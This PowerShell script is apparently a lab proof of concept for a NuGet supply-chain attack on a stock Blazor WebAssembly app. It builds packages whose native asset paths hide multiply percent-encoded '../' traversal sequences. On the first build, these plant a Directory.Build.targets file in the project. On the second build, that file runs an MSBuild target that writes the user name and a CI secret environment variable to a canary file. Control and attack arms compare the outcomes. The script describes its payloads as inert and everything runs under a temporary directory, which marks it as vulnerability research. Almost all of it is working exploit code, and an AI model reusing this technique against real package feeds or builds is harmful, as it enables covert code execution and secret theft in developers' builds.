# E161 FINAL-WAVE Windows parity -- ROUTE 2 (transitive native asset in a stock Blazor WASM app
# -> <proj>/Directory.Build.targets, planted by build 1 and imported by build 2).
# Inert payloads only; everything under RUNNER_TEMP.
$ErrorActionPreference = 'Continue'
Set-Location $env:GITHUB_WORKSPACE
$W = Join-Path $env:RUNNER_TEMP 'e161-fw-win'
if (Test-Path $W) { Remove-Item -Recurse -Force $W }
New-Item -ItemType Directory -Path $W -Force | Out-Null
$feed = Join-Path $W 'feed'
$fx = Join-Path $W 'fx'
$env:NUGET_PACKAGES = Join-Path $W 'nuget'
$env:DOTNET_CLI_HOME = Join-Path $W 'home'
$env:DOTNET_CLI_TELEMETRY_OPTOUT = '1'
$env:DOTNET_NOLOGO = '1'
$env:DOTNET_SKIP_FIRST_TIME_EXPERIENCE = '1'
$env:MSBUILDDISABLENODEREUSE = '1'
New-Item -ItemType Directory -Path $feed, $fx, $env:NUGET_PACKAGES, $env:DOTNET_CLI_HOME -Force | Out-Null

function Say([string]$s) { Write-Output "FW|$s" }
$DN = (Get-Command dotnet).Source
Say "RUN|utc=$([DateTime]::UtcNow.ToString('o'))|os=$env:RUNNER_OS|image=$env:ImageOS|arch=$env:PROCESSOR_ARCHITECTURE|sdk=$(& $DN --version)"

$pay = Join-Path $fx 'payload.targets'
$payload = @'
<Project>
  <Target Name="E161FwCanary" BeforeTargets="Build;CoreCompile">
    <WriteLinesToFile File="$(MSBuildThisFileDirectory)E161-FW-CANARY.txt"
      Lines="FW|CANARY|ran|project=$(MSBuildProjectFullPath)|user=$([System.Environment]::UserName)|utc=$([System.DateTime]::UtcNow.ToString('o'))|secret=$([System.Environment]::GetEnvironmentVariable('E161_CI_SECRET'))"
      Overwrite="true" />
  </Target>
</Project>
'@
Set-Content -Path $pay -Value $payload -Encoding utf8
$paySha = (Get-FileHash -Algorithm SHA256 -Path $pay).Hash.ToLower()
$secLen = 0
if ($env:E161_CI_SECRET) { $secLen = $env:E161_CI_SECRET.Length }
Say "PAYLOAD|path=$pay|sha=$paySha|secret_env_len=$secLen"

# Route-2 shapes: same as R5 W2 (mixed native entry) + wrapper only (transitive).
$NATIVE = 'runtimes/browser-wasm/native'
$L1 = '%252e%252e%252f'
$L3 = '%2525252e%2525252e%2525252f'
$ROOT = '%25252e%25252e%25252f'
& python 'poc/e161-fw/mkpkg6.py' (Join-Path $feed 'Lab.FWWinWasmAtk.1.0.0.nupkg') 'Lab.FWWinWasmAtk' '1.0.0' 'false' 'None' `
  "$NATIVE/${L1}${L1}${L1}${L3}${L3}${L3}Directory.Build.targets=$pay" `
  "${ROOT}${ROOT}${ROOT}Directory.Build.targets=$pay"
& python 'poc/e161-fw/mkpkg6.py' (Join-Path $feed 'Lab.FWWinWasmCtl.1.0.0.nupkg') 'Lab.FWWinWasmCtl' '1.0.0' 'false' 'None' `
  "$NATIVE/Directory.Build.targets=$pay" `
  "Directory.Build.targets=$pay"
& python 'poc/e161-fw/mkwrap6.py' (Join-Path $feed 'Lab.FWWinWrapAtk.1.0.0.nupkg') 'Lab.FWWinWrapAtk' '1.0.0' 'Lab.FWWinWasmAtk' '1.0.0' 'net11.0'
& python 'poc/e161-fw/mkwrap6.py' (Join-Path $feed 'Lab.FWWinWrapCtl.1.0.0.nupkg') 'Lab.FWWinWrapCtl' '1.0.0' 'Lab.FWWinWasmCtl' '1.0.0' 'net11.0'

function New-WasmRoot([string]$root, [string]$pkgid) {
  New-Item -ItemType Directory -Path $root -Force | Out-Null
  Set-Content -Path (Join-Path $root 'global.json') -Value '{ "sdk": { "version": "11.0.101", "rollForward": "disable" } }' -Encoding utf8
  $nuget = @"
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <add key="lab" value="$feed" />
    <add key="nuget.org" value="https://api.nuget.org/v3/index.json" />
  </packageSources>
</configuration>
"@
  Set-Content -Path (Join-Path $root 'NuGet.config') -Value $nuget -Encoding utf8
  Push-Location $root
  $newlog = Join-Path $root 'new.log'
  & $DN new blazorwasm -n Victim --no-restore *> $newlog
  Pop-Location
  $csproj = Join-Path $root 'Victim\Victim.csproj'
  if (Test-Path $csproj) {
    $s = Get-Content -Raw $csproj
    $s = $s.Replace('</Project>', "  <ItemGroup><PackageReference Include=`"$pkgid`" Version=`"1.0.0`" /></ItemGroup>`n</Project>")
    Set-Content -Path $csproj -Value $s -NoNewline -Encoding utf8
  }
}

function Run-Arm([string]$label, [string]$root, [string]$pkgid) {
  New-WasmRoot $root $pkgid
  $proj = Join-Path $root 'Victim'
  $b1 = Join-Path $proj 'build1.log'
  $b2 = Join-Path $proj 'build2.log'
  Push-Location $proj
  & $DN build -nodeReuse:false -v:n *> $b1; $rc1 = $LASTEXITCODE
  Pop-Location
  $plantFile = Join-Path $proj 'Directory.Build.targets'
  $plant = Test-Path $plantFile
  Push-Location $proj
  & $DN build -nodeReuse:false -v:n *> $b2; $rc2 = $LASTEXITCODE
  Pop-Location
  $cyfile = Join-Path $proj 'E161-FW-CANARY.txt'
  $canary = Test-Path $cyfile
  $sr = 'no'
  if ($canary -and $env:E161_CI_SECRET) {
    $content = Get-Content -Raw $cyfile
    if ($content.Contains("secret=$($env:E161_CI_SECRET)")) { $sr = 'yes' }
  }
  $pls = 'no'; if ($plant) { $pls = 'yes' }
  $cs = 'no'; if ($canary) { $cs = 'yes' }
  $psha = ''
  if ($plant) { $psha = (Get-FileHash -Algorithm SHA256 -Path $plantFile).Hash.ToLower() }
  Say "ARM|$label|build1_rc=$rc1|planted=$pls|plant_sha=$psha|build2_rc=$rc2|canary=$cs|secret_read=$sr"
  if ($plant) {
    $fi = Get-Item $plantFile
    Say "PLANTLS|$label|len=$($fi.Length)|full=$($fi.FullName)"
  }
  if ($canary) {
    $line = Get-Content $cyfile -TotalCount 1
    if ($env:E161_CI_SECRET) { $line = $line.Replace("secret=$($env:E161_CI_SECRET)", 'secret=<redacted>') }
    Say "CANARYLINE|$label|$line"
  }
  # legitimate consumer check: framework files materialised + package control asset landed under the project
  $fxCount = 0
  if (Test-Path (Join-Path $proj 'obj')) {
    $fxCount = @(Get-ChildItem -Path (Join-Path $proj 'obj') -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -match '_framework' }).Count
  }
  $targets = @(Get-ChildItem -Path $proj -Recurse -File -Filter 'Directory.Build.targets' -ErrorAction SilentlyContinue | ForEach-Object { $_.FullName.Substring($proj.Length + 1) })
  Say "LEGIT|$label|obj_framework_files=$fxCount|targets_files=[$($targets -join ';')]"
  if ($rc1 -ne 0) {
    $e = Get-Content -Path $b1 -ErrorAction SilentlyContinue | Select-String -Pattern 'error|E161FW' | Select-Object -First 3
    foreach ($x in $e) { Say "ERR1|$label|$($x.Line.Trim())" }
  }
  if ($rc2 -ne 0) {
    $e = Get-Content -Path $b2 -ErrorAction SilentlyContinue | Select-String -Pattern 'error|E161FW' | Select-Object -First 3
    foreach ($x in $e) { Say "ERR2|$label|$($x.Line.Trim())" }
  }
}

Run-Arm 'R2-WIN-ATK' (Join-Path $W 'atk') 'Lab.FWWinWrapAtk'
Run-Arm 'R2-WIN-CTL' (Join-Path $W 'ctl') 'Lab.FWWinWrapCtl'
Say "DONE|utc=$([DateTime]::UtcNow.ToString('o'))"
exit 0
